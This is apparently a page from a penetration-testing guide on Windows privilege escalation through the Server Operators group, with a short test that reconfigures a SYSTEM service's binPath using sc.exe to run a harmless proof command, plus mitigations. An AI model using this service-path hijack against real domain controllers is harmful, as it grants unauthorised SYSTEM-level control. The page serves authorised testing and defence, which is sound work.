[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Privileged groups

# Server Operators

| Reference | Details |
|---|---|
| **Summary** | Group members can change and restart services on domain controllers. |
| **Impact** | Command execution as `SYSTEM` on a domain controller. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-732](https://cwe.mitre.org/data/definitions/732.html) |
| **Tools** | sc, PsService |
| **Remediation** | Keep the group empty and delegate only the tasks that are needed. |
| **Practice** | 1 step-by-step test |

## What it is

Members can log on to domain controllers, manage services and back up files. A member can change the program path of a service that runs as `SYSTEM`.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Change a service path</b></summary>

**Goal:** Prove control over a `SYSTEM` service.

**Method:** Choose a service that is not critical, change its path, start it and restore it.

**Steps**

1. Check the service account and save the current path:

```cmd
sc.exe qc SERVICE
```

2. Check your rights on the service:

```cmd
PsService.exe security SERVICE
```

3. With approval, set a harmless command:

```cmd
sc.exe config SERVICE binPath= "cmd /c whoami > C:\Test\proof.txt"
sc.exe stop SERVICE
sc.exe start SERVICE
```

The start command reports an error, because `cmd` is not a service. The command still runs.

4. Read `proof.txt`, restore the original path and start the service.

</details>

## Mitigation

- Keep the group empty.
- Use delegated rights for single tasks.
- Alert on event 7045 and on changes to service paths.

---

Previous: [Print Operators](11-print-operators.md) | Next: [User Account Control (UAC)](13-user-account-control.md)
